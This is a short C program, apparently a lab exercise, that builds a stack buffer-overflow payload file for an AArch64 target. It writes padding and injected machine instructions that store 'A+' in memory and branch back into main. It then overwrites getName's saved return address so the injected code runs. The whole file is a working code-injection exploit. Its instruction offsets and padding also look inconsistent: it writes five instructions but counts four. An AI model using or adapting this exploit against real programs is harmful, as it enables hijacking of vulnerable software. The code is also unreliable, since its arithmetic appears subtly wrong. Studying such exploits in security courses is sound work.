#include <stdio.h>
#include "miniassembler.h"

int main(void) {
    FILE *psFile;
    size_t i, padding;
    unsigned long ulData, shellcode_addr, pc_addr;
    unsigned int uiData;
    char name[] = "Lakshit";

    psFile = fopen("dataA", "w");

    /* Write name and null terminator, then pad */
    fwrite(name, sizeof(char), sizeof(name), psFile);
    padding = (4 - (sizeof(name) % 4)) % 4;
    for (i = 0; i < padding; i++) {
        putc('\0', psFile);
    }

    shellcode_addr = 0x420058UL + sizeof(name) + padding;

    /* mov w2, #0x00002B41 ('A+\0', little endian) */
    pc_addr = shellcode_addr;
    uiData = MiniAssembler_mov(2, 0x2B41);
    fwrite(&uiData, sizeof(unsigned int), 1, psFile);

    /* adr x1, 0x420044 */
    pc_addr = shellcode_addr + 1U * sizeof(unsigned int);
    uiData = MiniAssembler_adr(1, 0x420044UL, pc_addr);
    fwrite(&uiData, sizeof(unsigned int), 1, psFile);

    /* str w2, [x1] */
    uiData = MiniAssembler_strb(2, 1);
    fwrite(&uiData, sizeof(unsigned int), 1, psFile);

    /* mov w2, #0x00007325 ('%s\0', little endian) */
    pc_addr = shellcode_addr;
    uiData = MiniAssembler_mov(2, 0x7325);
    fwrite(&uiData, sizeof(unsigned int), 1, psFile);

    /* b 0x40089c (<main+64>) */
    pc_addr = shellcode_addr + 3U * sizeof(unsigned int);
    uiData = MiniAssembler_b(0x40089cUL, pc_addr);
    fwrite(&uiData, sizeof(unsigned int), 1, psFile);

    /* Pad before overwriting getName's x30 */
    for (i = 0; i < (48 - sizeof(name) - padding - 4U * sizeof(unsigned int)); i++) {
        putc('\0', psFile);
    }

    /* Overwrite getName's x30 */
    ulData = shellcode_addr;
    fwrite(&ulData, sizeof(unsigned long), 1, psFile);

    fclose(psFile);
    return 0;
}
